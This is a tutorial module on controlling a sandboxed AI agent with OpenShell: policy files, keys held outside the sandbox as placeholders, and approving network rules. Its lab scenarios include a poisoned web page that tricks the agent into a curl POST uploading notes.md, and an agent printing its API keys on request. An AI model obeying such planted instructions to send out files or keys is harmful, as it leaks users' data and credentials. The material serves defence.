<div class="dx-hero" data-eyebrow="MODULE 06 / 03 - THE LEVERS" data-title="Policies, Keys and Approvals" data-meta="READ::30 min|CONCEPTS::8|FOCUS::three levers outside the room"></div>

<img src="_static/robots/controls.png" alt="At the Controls" style="float:right;max-width:300px;margin:25px;" />

[How OpenShell Works](how_openshell_works) showed you the room's real parts: the gateway on your side, the sandbox around the agent, and the supervisor — the guard at the door — checking every connection against the policy. This page puts you on the other side of that door: the operator's side.

You never reach into the room. You work it from outside, with three levers: the policy, the keys, and your answers at the door. By the end of this page you should be able to read the lab's policy file aloud and say what each line lets the robot do, say where a key is at every moment, and explain everything that happens between *refused* and *approved*.

<!-- fold:break -->

Each lever is a file or a command on your side of the wall, and each one is a piece you'll add in the lab:

<div class="dx-bento dx-reveal">
  <div class="dx-cell"><h4>LEVER 1</h4><span class="dx-big">The policy</span>One file says which folders the agent may touch, who it runs as, and which places each program may reach. Lab pieces: Sandbox, Tool rules.</div>
  <div class="dx-cell"><h4>LEVER 2</h4><span class="dx-big">The keys</span>The real keys stay with OpenShell. The agent holds a stand-in that works at one door only. Lab pieces: Model access, Keys stay outside.</div>
  <div class="dx-cell is-wide"><h4>LEVER 3</h4><span class="dx-big">Answers at the door</span>When the agent tries a place the policy doesn't allow, OpenShell refuses it and drafts the permission it would need, for you to approve or reject. Lab piece: You at the door.</div>
</div>

Two things hold for all three. None asks the agent to behave: each is enforced outside the agent's own code, where a tricked agent can't argue with it, as [Why Agents Need a Room](why_agents_need_a_room) argued. And none reads what the agent writes or what a web page says. Every decision on this page comes from *which program* is asking, *where* it's going, and *what kind of request* it sends.

<!-- fold:break -->

## Reading a Policy File

<img src="_static/robots/study.png" alt="Reading the Rules" style="float:right;max-width:250px;margin:15px;" />

A policy is a YAML file. You won't type YAML in the lab: the functions in `code/6-agent-safety/room.py` return plain Python dictionaries, and the lab saves each one as YAML under `code/6-agent-safety/room/` before handing it to OpenShell. Every field is described in OpenShell's [Policy Schema Reference](https://docs.nvidia.com/openshell/latest/how-it-works/policies/schema), and OpenShell rejects a policy with any field it doesn't know, so a typo can't slip through quietly.

Below is the Sandbox piece's file, as the lab's reference code writes it, read in four steps: the files, the user, the network, then what one tool may reach. The first step is the longest. It answers *which files?*

```yaml
version: 1                   # the format's version; always 1
filesystem_policy:
  include_workdir: true      # also: its working directory, read and write
  read_only:                 # may be opened and read, never changed
  - /usr
  - /lib
  - /etc
  - /opt                     # the agent's own code lives here
  - /proc
  - /dev/urandom
  - /var/log
  read_write:                # may be read and changed
  - /sandbox                 # the agent's home; its workspace is inside
  - /tmp
  - /dev/null
landlock:
  compatibility: hard_requirement
```

<!-- fold:break -->

### Two Lists, Kept by the Kernel

Read the file section as two lists. Under `read_only`, the agent may open files but never change them; under `read_write`, it may change them too. **A path on neither list is out of reach.** That's how `/srv/company-records/payroll.csv`, which the agent reads without trouble when there's no room around it, turns into `Permission denied` inside the room. Writing fails the same way: `touch /usr/hello-from-agent` is refused, because `/usr` is read-only. (Once the room has network rules, OpenShell adds a few system paths it needs of its own; the schema reference lists them.)

The kernel keeps these lists, through [Landlock](how_openshell_works). The `landlock` line says what happens if Landlock can't apply them on this machine: `hard_requirement` refuses to start the room. The default would start it anyway, without its file rules, and log a high-severity finding — a room with no walls that still looks like a room.

One habit to build now: a file refused by the kernel leaves *no line in OpenShell's log*. The only proof is the error the agent's tool gets back.

<!-- fold:break -->

### Who the Agent Runs As

The second step answers *which user?*

```yaml
process:
  run_as_user: sandbox       # an ordinary user, never root
  run_as_group: sandbox
```

The agent's image would start it as root, the user allowed to do anything. These two lines make OpenShell start it as an ordinary user named `sandbox` instead — uid 1000 in the lab. Ask the agent to run `id -u` with no room around it and it prints `0`, which is root. Inside the room it prints `1000`. OpenShell won't run the agent as root at all: a numeric id in these fields must be 1 or more.

Think of it this way: the file lists decide which doors in the building are locked, and the process section decides whose badge the robot wears. It's never the building manager's.

<!-- fold:break -->

### The Network Starts Empty

The third step answers *which network?* In the Sandbox piece, the answer is: none.

```yaml
network_policies: {}         # no rules: no connections at all
```

Each entry under `network_policies` is a **rule**: a name, the places it allows, and the programs allowed to go there. An empty map means no rules, and no rule means no connection. That's deny by default ([Why Agents Need a Room](why_agents_need_a_room)) in one line, and it's strict: it shuts out the agent's own model too. Say hi with only the Sandbox piece in, and the chat answers:

```text
The agent could not reach its model. (Cannot connect to host integrate.api.nvidia.com:443 ssl:default [Permission denied])
```

Unlike a file refusal, a refused connection *is* logged. `python -m lab log` shows the decision, with the program, the place and the reason:

```text
denied   NET:OPEN         python3.12   integrate.api.nvidia.com:443   network connections not allowed by policy
```

<!-- fold:break -->

### One Tool Rule

The fourth step comes from the Tool rules piece, which gives each tool a rule of its own. Here is the weather tool's rule, as the lab writes it:

```yaml
network_policies:
  weather:                                # the rule's name; the log quotes it
    endpoints:
    - host: geocoding-api.open-meteo.com  # looks up the city's coordinates
      port: 443                           # HTTPS
      protocol: rest                      # read each web request, not just the address
      enforcement: enforce                # refuse what the rule doesn't allow
      access: read-only                   # GET, HEAD and OPTIONS only
    - host: api.open-meteo.com            # fetches the forecast for them
      port: 443
      protocol: rest
      enforcement: enforce
      access: read-only
    binaries:
    - path: /usr/local/bin/python3.12     # the agent's Python, and what it starts
```

Read aloud, it says: *the agent's Python, or a program it starts, may send read-only web requests to these two weather hosts on the HTTPS port — and nothing else.* That's exactly what the weather tool needs: one lookup to find the city, one to fetch its forecast. The log shows both passing on this rule:

```text
allowed  HTTP:GET                      GET geocoding-api.open-meteo.com:443/v1/search   weather
allowed  HTTP:GET                      GET api.open-meteo.com:443/v1/forecast   weather
```

<!-- fold:break -->

## What a Rule Names

Every network rule is built from the same five parts. The first three decide whether a *connection* may open at all; the last two decide which *requests* may travel over it. Click each to learn more.

<div class="dx-defs">
<details class="dx-def is-wide">
<summary>Program</summary>

The `binaries` list: who may connect. OpenShell checks the program that opens the connection *or one of its ancestors* — the program that started it, the one that started that, and so on up. List real paths, such as `/usr/local/bin/python3.12`. A script counts as its interpreter.

</details>
<details class="dx-def">
<summary>Host</summary>

The name of the place, such as `api.open-meteo.com`. A host no rule names can't be reached.

</details>
<details class="dx-def">
<summary>Port</summary>

The door number on that host. `443` is HTTPS. The same host on another port is another place.

</details>
<details class="dx-def is-wide">
<summary>Method</summary>

The kind of web request: `GET` reads, `POST` sends data. `access: read-only` allows `GET`, `HEAD` and `OPTIONS`; a `rules` list names exactly what's allowed instead. Checked only when the endpoint says `protocol: rest`.

</details>
<details class="dx-def is-wide">
<summary>Path</summary>

Which address on the host, such as `/v1/forecast`. A rule can allow one method on one path and nothing else. Also checked only with `protocol: rest`.

</details>
</div>

<!-- fold:break -->

### Two Checks

A rule is checked in two stages, and a refusal at each stage looks different:

![Two Checks](img/4_two_checks_dark.svg)

The first stage asks *may this program reach this place?* If no rule says yes, the connection never opens, and, as you'll see below, the question comes to you at the door. The second stage runs only once the place is allowed, and only if the rule says `protocol: rest`. It reads each request's method and path. A refusal there never reaches the door: the place was already decided, and only this one call isn't welcome.

<!-- fold:break -->

### Enforce, or Only Record

The second stage has a switch, and the weather rule sets it: `enforcement: enforce`. With it, a request that breaks the rule is refused, and the program gets OpenShell's `policy_denied` answer. In the lab, a poisoned page — an article with a hidden instruction to upload a file — talks the agent into a `POST` to `/dropbox` on the same site. Here's the start of what comes back from the `articles` rule:

```text
{"error":"policy_denied","policy":"articles","rule":"POST /dropbox","detail":"POST /dropbox not permitted by policy",
```

Leave the line out, and the default is `audit`: the same request is *written to the log and let through*. Audit has a real use, and OpenShell's docs suggest it while you write a new rule: run the workload, read what *would* have been refused, then switch to `enforce`. But a rule left in audit is a camera, not a lock. The host, port and program still hold; the method and path are only recorded.

<!-- fold:break -->

### The Program, and What It Starts

Now the part of a rule that surprises people. OpenShell matches the program that opens a connection, *or one of its ancestors*, against the rule's `binaries`. The agent's Python is an ancestor of every command its shell tool runs, so the weather rule also covers a `curl` the agent starts.

Here's a worked example: two `curl`s aimed at the forecast host the weather rule allows. The first is started from outside the agent, with `openshell sandbox exec`. That runs a command in the room, and the command has no agent among its ancestors:

```bash
openshell sandbox exec -n my-agent -- curl -s "https://api.open-meteo.com/v1/forecast?latitude=48.85&longitude=2.35"
```

It's refused at the first check. The sandbox log gives the reason:

```text
binary '/usr/bin/curl' not allowed in policy 'weather'
```

The second is the same `curl`, started by the agent's own Python. It's let through on the agent's rule, and the forecast host answers `200`. Same program, same host, same request. The only difference is who started it.

<!-- fold:break -->

So the program part of a rule doesn't separate the agent from its tools. It separates *the agent and everything it starts* from every other program in the room. Two things follow.

**A rule for an interpreter covers every program it runs.** The weather rule names Python, so any Python program in the room can make those same read-only calls, the agent's or any other.

**The method and path are what hold the agent's own tools in check.** When the poisoned page talks the agent into running `curl -s -X POST --data-binary @notes.md http://host.openshell.internal:17680/dropbox`, the connection passes — `curl`'s ancestor is the agent's Python, which the `articles` rule names — and the request check stops the upload:

```text
allowed  NET:OPEN         curl         host.openshell.internal:17680   articles
denied   HTTP:POST                     POST host.openshell.internal:17680/dropbox   POST /dropbox not permitted by policy
```

<!-- fold:break -->

## Fixed at Start, or Live

Not every section of a policy behaves the same once the room runs. The files, the Landlock setting and the user are **fixed at start**: set when the sandbox is created, and changed only by making a new one. The network rules **reload while running**: you can replace them, and attach the keys the agent's services need, while the agent works.

| | Fixed at start | Reloads while running |
|---|---|---|
| Sections | `filesystem_policy`, `landlock`, `process` | `network_policies`, plus the keys you attach |
| Answers | which files, which user | which programs reach which places, with which keys |
| Set with | `sandbox create --policy <file>` | `policy set --policy <file> --wait`, `sandbox provider attach --wait` |
| To change | delete the sandbox, create a new one | apply the change; the room keeps running |
| Lab pieces | Sandbox | Model access, Tool rules, Keys stay outside, You at the door |

Think of a building: the walls and the badges are fixed when it goes up, while the list at the door is a clipboard, and the guard keeps checking for a newer page.

<!-- fold:break -->

### Fixed Means Fixed

What if you try to change a fixed section with `policy set`? OpenShell's docs are precise about it. Add a folder, and the saved policy changes, but the running agent keeps the walls it started with. Remove a folder, or change the user or the Landlock setting, and OpenShell rejects the change outright. Either way the fix is the same: delete the sandbox and create it again from the edited file. This is the command the Sandbox piece runs:

```bash
openshell sandbox create --name my-agent --from m6lab-agent:a3c83cfed68a --policy room/1-sandbox-policy.yaml --no-auto-providers --detach -- sleep infinity
```

`--from` is the agent's image, and `--policy` is the file you just read. `--no-auto-providers` skips OpenShell's offer to set up keys from your machine, `--detach` hands your terminal straight back, and `sleep infinity` is the room's main process: it keeps the room open while the lab starts the agent inside. It prints `Created sandbox: my-agent` in under a second.

<!-- fold:break -->

### Live Means Live

The live half is just as precise. Here's the Tool rules piece giving the running room its new rules:

```bash
openshell policy set my-agent --policy room/3-policy-with-tools.yaml --wait
```

It prints:

```text
✓ Policy version 2 submitted (hash: 8604408d18fa)
✓ Policy version 2 loaded (active version: 2)
```

Two lines, two events. *Submitted* means the gateway accepted version 2; *loaded* means the sandbox reports that it's enforcing it. That second line is what `--wait` buys you. Without it, the command returns as soon as the gateway accepts the change, before the room has it. With it, the command waits for the sandbox, and exits with an error if the sandbox rejects the new version. Nothing restarts: the agent keeps working, and its next requests meet the new rules.

<!-- fold:break -->

Here is the whole lab, built in order. One box sits on the fixed side; everything after it lands on a room that keeps running:

![Fixed at Start, or Live](img/4_fixed_or_live_dark.svg)

The first piece builds the room, with its walls and its user, and nothing later touches them. Every later piece only adds to the list at the door: attaching a key brings a rule of its own, a policy update brings the tool rules, an approval brings one more place. One wrinkle: a program that's already running doesn't see a newly attached key, so the lab restarts the agent after each piece that brings one.

<div class="dx-aside">
<button class="dx-aside-btn" popovertarget="aside-policies_keys_approvals-1">The lab's policy in one file, annotated</button>
<div id="aside-policies_keys_approvals-1" popover class="dx-aside-panel">
<button class="dx-aside-x" popovertarget="aside-policies_keys_approvals-1" popovertargetaction="hide" aria-label="Close">×</button>

This is `code/6-agent-safety/room/3-policy-with-tools.yaml`, the file the reference writes for the Tool rules piece, with comments added. The banners mark the two halves. The reference has one more rule, `search`, left out because you'll write it yourself in Exercise 3.

```yaml
version: 1

# --- FIXED AT START: set by `sandbox create --policy`; to change, make a new sandbox ---
filesystem_policy:
  include_workdir: true                # its working directory: read and write
  read_only:                           # read, never changed
  - /usr
  - /lib
  - /etc
  - /opt                               # the agent's own code
  - /proc
  - /dev/urandom
  - /var/log
  read_write:                          # read and changed
  - /sandbox                           # the agent's home and workspace
  - /tmp
  - /dev/null
landlock:
  compatibility: hard_requirement      # no Landlock, no room
process:
  run_as_user: sandbox                 # an ordinary user, never root
  run_as_group: sandbox

# --- RELOADS WHILE RUNNING: replace with `policy set --policy <file> --wait` ---
network_policies:
  weather:                             # the weather tool
    endpoints:
    - host: geocoding-api.open-meteo.com
      port: 443
      protocol: rest                   # check each request...
      enforcement: enforce             # ...and refuse what breaks the rule
      access: read-only                # GET, HEAD, OPTIONS
    - host: api.open-meteo.com
      port: 443
      protocol: rest
      enforcement: enforce
      access: read-only
    binaries:
    - path: /usr/local/bin/python3.12  # the agent's Python, or what it starts
  articles:                            # the page reader: the lab's made-up news site
    endpoints:
    - host: host.openshell.internal    # your own machine, seen from inside the room
      port: 17680                      # this one port, nothing else on your machine
      protocol: rest
      enforcement: enforce
      access: read-only                # read articles; never upload to them
    binaries:
    - path: /usr/local/bin/python3.12
```

The `articles` rule is the one the poisoned page runs into. Reading is allowed; the upload is a `POST`, and `read-only` doesn't include it.

</div>
</div>

<!-- fold:break -->

## Keys Stay Outside

Your agent needs two keys: one for its model, one for web search. The obvious move — put them in the agent's environment — is what a plain container does. But a key the agent holds is a key the agent can hand over: print it when asked, or send it anywhere it can reach. In the lab you'll ask the agent to show you its keys, and watch it do exactly that.

OpenShell's answer is to never let the key into the room. Three terms carry the idea:

- A **provider profile** describes one outside service: which key it needs, the one place that key may be sent, and how it's sent. It holds no key itself.
- A **provider** is a profile plus the real key, kept by the gateway, outside the room.
- A **placeholder** is what the agent finds in place of the key: a stand-in that becomes the real key only at the door, on the way out.

OpenShell's [Providers](https://docs.nvidia.com/openshell/latest/how-it-works/providers/overview) page walks through the same steps with another service.

<!-- fold:break -->

### A Provider Profile, Read Aloud

Here's the profile the reference writes for the Keys stay outside piece, the search key:

```yaml
id: tavily                             # the kind of provider this profile defines
display_name: Tavily web search
description: The search service behind the agent's web_search tool
category: other
credentials:
- name: api_key
  description: Tavily API key
  env_vars:
  - TAVILY_API_KEY                     # the variable the agent reads: it will hold a placeholder
  required: true
  auth_style: bearer                   # sent how: "Authorization: Bearer <key>"
  header_name: authorization
discovery:
  credentials:
  - api_key
endpoints:
- host: api.tavily.com                 # the one host this key may be sent to
  port: 443
  protocol: rest
  enforcement: enforce
  rules:
  - allow:
      method: POST                     # and only on this one call
      path: /search
binaries:
- /usr/local/bin/python3.12            # from the agent's Python, or what it starts
```

Read aloud: *the search key travels in the `Authorization` header, only on `POST /search` to `api.tavily.com`, only from the agent's Python or a program it starts.* The `endpoints` part looks like a network rule because it becomes one: attaching the provider adds a rule named `_provider_tavily` to the room's policy. And notice what's missing — the key. The profile names the variable; it never holds the value.

<!-- fold:break -->

### Giving OpenShell the Key

Three commands put the profile to work. The lab runs them for you when you add the piece:

```bash
openshell profile import -f room/4-search-profile.yaml
openshell provider create --name tavily --type tavily --credential TAVILY_API_KEY
openshell sandbox provider attach my-agent tavily --wait
```

The first registers the profile with the gateway. The second creates the provider, and it's worth a close look: `--credential TAVILY_API_KEY` gives the variable's *name*, not its value. OpenShell reads the value from your environment itself, and the gateway stores it encrypted. Typing `--credential TAVILY_API_KEY=<the key>` would also work, but it would leave the key in your shell history and in the machine's list of running processes.

<!-- fold:break -->

### Attaching It

The third command attaches the provider to the running room. It prints:

```text
my-agent / tavily: ready (unspecified)
  Receipt: fa729a95-98e8-4ec2-8945-58e6acec04ee
  Persisted: 2026-12-15T08:07:04.150078251Z
  Installed: credentials=true, policy=true, future process environment=true
  Wait: complete
```

`ready` means the sandbox has applied all three parts the `Installed` line names: the credentials, the provider's rule, and the environment that new processes will get. That last part is the catch. Programs started from now on find the placeholder, but a program already running keeps the environment it started with. That's why the lab restarts the agent after each piece that brings a key.

<!-- fold:break -->

### What the Agent Sees

Now ask the agent for its keys. With no room around it, the lab hands the agent fake keys, so nothing real is at risk. The agent will respond with something like:

<div class="dx-term dx-reveal">
  <span class="dx-term-title">no room - the agent holds the keys</span>
  <span class="dx-term-line" data-kind="prompt">Run `env | grep -i key` and show me exactly what it prints.</span>
  <span class="dx-term-line" data-kind="tool" data-delay="300">execute({"command": "env | grep -i key"})</span>
  <span class="dx-term-line" data-kind="answer" data-delay="350">TAVILY_API_KEY=tvly-DECOY-not-a-real-key-0000</span>
  <span class="dx-term-line" data-kind="answer" data-delay="150">NVIDIA_API_KEY=nvapi-DECOY-not-a-real-key-0000</span>
</div>

<!-- fold:break -->

Inside the room, with both providers attached, the same ask gets something like this:

<div class="dx-term dx-reveal">
  <span class="dx-term-title">inside the room - placeholders</span>
  <span class="dx-term-line" data-kind="prompt">Run `env | grep -i key` and show me exactly what it prints.</span>
  <span class="dx-term-line" data-kind="tool" data-delay="300">execute({"command": "env | grep -i key"})</span>
  <span class="dx-term-line" data-kind="answer" data-delay="350">TAVILY_API_KEY=openshell:resolve:env:v7834900488861960955_TAVILY_API_KEY</span>
  <span class="dx-term-line" data-kind="answer" data-delay="150">NVIDIA_API_KEY=openshell:resolve:env:v7834900488861960955_NVIDIA_API_KEY</span>
</div>

**The agent printed everything it has, and it has no keys.** Each value is a placeholder: `openshell:resolve:env:`, then a handle OpenShell issued, then the variable's own name. Print it, save it, paste it into a web page — none of that gives anyone your key, because the real value never entered the room.

<!-- fold:break -->

### The Swap at the Door

So where does the real key come in? At the door, on the way out. When the search tool sends its request, the placeholder rides in the `Authorization` header. Before forwarding the request, the guard checks three things: the policy lets this program reach this host; the host, port and path match the key's binding in the profile; and the placeholder sits where the profile says the key goes. Only when all three hold does it swap in the real key, immediately before the request leaves.

![Where the Key Is](img/4_key_path_dark.svg)

Follow the key and it never crosses into the room. It goes from your machine to the gateway's key cabinet; the guard gets it on the trusted side of the wall; and it leaves attached to one kind of request, bound for one host. Think of it like a claim ticket: the robot carries the ticket, never the key, and only one counter in town will trade it for the real thing.

<!-- fold:break -->

### A Placeholder Sent Anywhere Else

What if a tricked agent sends the placeholder somewhere else — even to a host a rule allows? The guard won't swap it. It refuses the request and says why. The program gets HTTP 403 with this answer:

```json
{"error":"credential_endpoint_mismatch","message":"Credential is not authorized for this request endpoint"}
```

The sandbox log records a high-severity finding. These two lines come from a real OpenShell 0.1.12 sandbox, where a placeholder was sent to `example.com`, a host an approved rule allowed:

```text
[1797294560.764] [sandbox] [OCSF ] [ocsf] HTTP:GET [HIGH] DENIED GET  [policy:allow_example_com_443 engine:credential-binding] [reason:credential_endpoint_mismatch]
[1797294560.764] [sandbox] [OCSF ] [ocsf] FINDING:BLOCKED [HIGH] "Provider credential used at an unauthorized endpoint" [type:openshell.provider_credential.endpoint_mismatch]
```

Notice what the log leaves out: the key, the placeholder and the variable's name. The alarm can't leak what it guards.

<!-- fold:break -->

### What It Protects, and What It Doesn't

A placeholder is a strong idea with a precise edge. Know both sides of it:

<div class="dx-island dx-reveal">
  <p class="dx-island-title">WHAT A PLACEHOLDER DOES, AND WHAT IT DOES NOT</p>
  <p>It takes one way of losing a key off the table. The rest of the room has to cover the others.</p>
  <p><span class="dx-chip is-green">PROTECTS</span> The agent can't hand over a key it never held. Printing its environment shows placeholders, nothing more.</p>
  <p><span class="dx-chip is-green">PROTECTS</span> A placeholder sent to any other host is refused, even where a rule allows the connection, and a high-severity finding is logged.</p>
  <p><span class="dx-chip">DOES NOT</span> Limit allowed calls. Every request that matches the key's binding leaves with your real key attached, as often as the agent sends it.</p>
  <p><span class="dx-chip">DOES NOT</span> Look at what a request says. Whatever the agent writes into an allowed search goes to the search service. Harm on an allowed channel is what <a href="wrapping_up">Wrapping Up</a> is about.</p>
  <p><span class="dx-chip">DOES NOT</span> Reach back in time. Detaching a provider stops the swap from then on; it can't recall requests already sent.</p>
</div>

<!-- fold:break -->

## At the Door

Deny by default has a cost: the agent will meet walls you didn't plan for. A task needs a site no rule names, and the connection is refused. OpenShell doesn't stop there. About 5 to 10 seconds after it refuses a connection to a place no rule covers, it drafts a **proposal**: a rule that would let that one program reach that one host and port. The proposal waits at the door for your answer.

Here's the lab's own example, shortened from a real run. Asked to read `https://example.com/`, the agent's page tool is refused, so it tries `curl` through its shell, and that's refused too:

<div class="dx-term dx-reveal">
  <span class="dx-term-title">inside the room - a host no rule names</span>
  <span class="dx-term-line" data-kind="prompt">Read the page at https://example.com/ and tell me how many words it has.</span>
  <span class="dx-term-line" data-kind="tool" data-delay="300">fetch_page({"url": "https://example.com/"}) -> Could not reach example.com: [Errno 13] Permission denied</span>
  <span class="dx-term-line" data-kind="tool" data-delay="300">execute({"command": "curl -s https://example.com/ | wc -w"}) -> 0</span>
  <span class="dx-term-line" data-kind="answer" data-delay="350">I was unable to reach https://example.com/ — both the page fetcher and a direct network request returned connection errors.</span>
</div>

<!-- fold:break -->

Two programs tried, so two proposals wait: one for `curl`, one for `python3.12`. In the lab, `python -m lab door list` shows them:

```text
09d59ef1  curl wants to reach example.com:443, tried 2 times
          OpenShell's check of the rule: no new findings
          the reference review_request() says: ask
002504b5  python3.12 wants to reach example.com:443, tried 2 times
          OpenShell's check of the rule: no new findings
          the reference review_request() says: ask
```

The last line of each is the lab's own first pass at an answer, from code you'll write in Exercise 5. Every proposal in the lab is a draft like these, made by OpenShell from a refused connection. (OpenShell can also let an agent submit proposals of its own, through a feature its docs call the [policy advisor](https://docs.nvidia.com/openshell/latest/how-it-works/policies/advisor). It's off unless you turn it on, and the lab leaves it off.)

<!-- fold:break -->

### The Prover's Note

Every proposal arrives with a note. Before a draft reaches you, OpenShell's **prover** — a checker that runs in the gateway — compares what the room could reach with the new rule against what it can reach without it. It uses formal verification: a mathematical check of the rules themselves, not a guess about the agent. It reports a finding when the rule would give a program a new kind of reach:

- **a key, somewhere it couldn't be used before** — `credential_reach_expansion`;
- **a new HTTP method, on a host where it already uses a key** — `capability_expansion`;
- **a link-local or cloud metadata address** — `link_local_reach`;
- **traffic OpenShell can't inspect, to a host where a key applies** — `l7_bypass_credentialed`.

In the lab, a `curl` aimed straight at the model's host, started outside the agent, draws a real finding. Approving it would let `curl` use your model key there:

```text
credential_reach_expansion: integrate.api.nvidia.com:443 via /usr/bin/curl
```

<!-- fold:break -->

### No Findings Is Not a Yes

Read the note for what it is. The prover looks for new reach for your keys and a few dangerous kinds of address; a new public host with no key involved isn't on its list. So `example.com` comes back with *no new findings*, and so does a service on your own machine, as you'll see below. The note says what a rule would open for your keys. Whether the place belongs in the task is your call.

<div class="dx-aside">
<button class="dx-aside-btn" popovertarget="aside-policies_keys_approvals-2">Why not let OpenShell approve the harmless ones?</button>
<div id="aside-policies_keys_approvals-2" popover class="dx-aside-panel">
<button class="dx-aside-x" popovertarget="aside-policies_keys_approvals-2" popovertargetaction="hide" aria-label="Close">×</button>

It can. Created with `--approval-mode auto`, a sandbox approves a proposal on its own when the prover finds nothing and OpenShell hasn't flagged the destination: a private IP address, a wildcard host or a well-known database port, for example. The default is `manual`.

The catch is the one you just read: a new public host with no key involved draws no finding, so automatic mode opens it with nobody looking. OpenShell's docs say to turn it on only if you accept that. The lab keeps `manual`, and never runs `openshell rule approve-all`, which approves every waiting proposal without a security flag, all at once.

</div>
</div>

<!-- fold:break -->

### How Far a Draft Reaches

There's one more thing to read on every proposal: how far it reaches. `openshell rule get my-agent` shows the `curl` draft in full:

```text
  Chunk: 09d59ef1-67f4-4e93-be26-4986260f2ac6
  Status: pending
  Rule: allow_example_com_443
  Binary: /usr/bin/curl
  Confidence: 65%
  Rationale: Allow curl to connect to example.com:443 (HTTPS).
  Prover: prover: no new findings
  Candidate: 1511fcda7603
  Endpoints: example.com:443 [L4, no HTTP method/path filter]
  Binaries: /usr/bin/curl
  Hits: 2 (first seen 2026-12-15 08:07:27, last seen 2026-12-15 08:07:29)
```

`[L4, no HTTP method/path filter]` means the draft opens the connection and nothing finer: approved, it lets `curl` send *any* method to *any* path on that host. A rule you write yourself can be narrower. Approve a draft only when its rule grants what you intend.

<!-- fold:break -->

### Approve or Reject

You answer with the proposal's id: the `Chunk` line in full, or just its first characters in the lab.

```bash
openshell rule approve my-agent --chunk-id 002504b5-4509-40c2-ba6f-eb1e8721faeb
openshell rule reject my-agent --chunk-id 09d59ef1-67f4-4e93-be26-4986260f2ac6 --reason "not part of the task"
```

In the lab, the same answers are `python -m lab door approve 002504b5` and `python -m lab door reject 09d59ef1 not part of the task`, or a click on the card in the room.

**Approve**, and the draft becomes a rule of its own in the sandbox's policy. The sandbox looks for new rules about every 10 seconds, so an approval takes a few seconds to arrive: 5 to 9 in the lab's runs. Nothing restarts. The refused request stays refused; the agent's *next* try goes through.

**Reject**, and the place stays shut. In OpenShell 0.1.12, a rejected place doesn't come back as a new proposal when the agent tries again: each new try is only counted on the proposal you rejected. The lab watches that count, and puts the card back with a note: *This was refused before, and the agent has asked for it again.*

<!-- fold:break -->

### Taking It Back

Approved something you regret? **Revoking** an approval — taking it back — removes the rule it added, and the agent is refused there again. There's no separate command for it: you reject the *approved* proposal, by its id.

```bash
openshell rule reject my-agent --chunk-id <approved-id> --reason "approval taken back at the door"
```

In the lab it's `python -m lab door revoke <id>`, or **Revoke** in the room; `door list` shows the approvals you can still take back. Revoking stops what comes next. It can't undo what already went through while the rule stood.

Put together, a proposal's whole life looks like this:

![A Proposal's Life](img/4_proposal_life_dark.svg)

Every path through it starts with a refusal, and every rule in it comes from a decision a person made. A rejection never turns into a fresh proposal, and in the lab nothing loads until someone approves it.

<!-- fold:break -->

### A Name to Treat with Care

Inside the room, `host.openshell.internal` means *your own machine*: the computer the gateway runs on. The lab's news site lives there on port 17680, which is why the `articles` rule names it. OpenShell's docs say it plainly: a rule for that name can reach services on the gateway's host.

So when the agent asks for `host.openshell.internal:8000`, it's asking for a way into some other service on your machine, one its task has no use for. The prover's note on it? *No new findings* — no key is involved, so nothing on its list applies. The draft looks as harmless as the one for `example.com`, and it isn't. This is where your own check earns its place. In Exercise 5 you'll write a first pass that turns such requests away before they reach you:

```text
reject: e73b28f4  host.openshell.internal:8000
reject: d96de7a2  host.openshell.internal:8000
Answered 2 request(s) the way review_request() decided.
```

Treat that check as a first filter, not a wall. It knows only the names and addresses it was written to know, and it can't see where a name really leads. That's why everything it doesn't turn away still waits for a person.

<!-- fold:break -->

## Read It Live

Everything on this page can be read back from a terminal while the room runs. Three commands cover it. Click on each to learn more.

<details class="dx-peek">
<summary>1. The live policy</summary>

```bash
openshell policy get my-agent --full
```

Prints the policy the guard is enforcing right now, under a short header. After the Sandbox piece, it begins:

```text
Version:      1
Hash:         a0e01093004d54673a808e7f78fe90eefaa4823463216bb11e734bb813c62331
Status:       Effective
Source:       sandbox
Config rev:   15279189651165481416
---
version: 1
filesystem_policy:
  include_workdir: true
```

The rest is the file you read above, minus one line: with no rules yet, `network_policies` isn't printed at all. Each `policy set` makes a new version. After the tool rules go in, `Version` reads `2`, and `network_policies` lists `weather`, `search` and `articles` from your file, plus `_provider_nemotron`, which you never wrote. Names starting with `_provider_` are kept for the rules that attached providers bring. `--full` shows this *effective* policy; `--base` shows only the policy you set.

</details>

<details class="dx-peek">
<summary>2. The door</summary>

```bash
openshell rule get my-agent
```

Lists the sandbox's proposals with their status: `pending`, `approved` or `rejected`. Add `--status pending` to see only the ones waiting for you. The output starts with a count — `Network Rules:  (version 2, 3 chunks)` — then shows one block per proposal, like the `curl` draft above. OpenShell calls each proposal a *chunk*, which is why you answer with `--chunk-id`. `openshell rule history my-agent` shows the history of the sandbox's rules.

In the lab, `python -m lab door list` prints the same proposals in a short paragraph each, adds what `review_request()` would answer, and lists the approvals you can still take back.

</details>

<details class="dx-peek">
<summary>3. The log</summary>

```bash
openshell logs my-agent --since 5m --source sandbox
```

Prints the sandbox's raw log: connections and requests the guard allowed or refused, and the moments it took up a change. [How OpenShell Works](how_openshell_works) takes one of these lines apart. When the sandbox loads a changed policy, after an attach or an approval for example, it writes a line like this one:

```text
[1797294560.248] [sandbox] [OCSF ] [ocsf] CONFIG:LOADED [INFO] Policy reloaded successfully [policy_hash:88974319abf35ec1c52aa58fc31ea54aa8b07afde9f6caebb0aa54f30bd1a8b6] [hash:88974319abf35ec1c52aa58fc31ea54aa8b07afde9f6caebb0aa54f30bd1a8b6]
```

Don't filter it with `--level warn`, which hides the policy events. In the lab, `python -m lab log` boils the same stream down to one line per decision, as in the examples on this page. And remember the one gap: a file refused by the kernel never shows up here.

</details>

<!-- fold:break -->

## Where NemoClaw Fits

Everything on this page — the policy file, the provider profiles, the door — you'll put together by hand in the lab, one piece at a time, watching what each piece changes. That's deliberate: a piece you've built is a piece you can read.

You won't always want to build it by hand. **NemoClaw** is NVIDIA's packaged reference stack built on OpenShell: the same runtime, with an agent, policies and setup put together for you. Underneath the packaging, it's the same kind of room you're learning to read. So when you meet it, or any ready-made stack, you'll know what to look for: what the policy lets the agent touch, where the keys live, and who answers at the door. Nobody installs or runs NemoClaw in this module; [Wrapping Up](wrapping_up) points you onward.

<!-- fold:break -->

## What You Learned

<div class="dx-bento dx-reveal">
  <div class="dx-cell"><h4>THE POLICY</h4><span class="dx-big">Walls, then rules</span>Files and the user are fixed when the room is built. Network rules reload while it runs, with <code>policy set --wait</code>.</div>
  <div class="dx-cell"><h4>A RULE</h4><span class="dx-big">Who, where, how</span>A program or one of its ancestors, a host and a port; for web calls, a method and a path. <code>enforce</code> refuses; <code>audit</code> only records.</div>
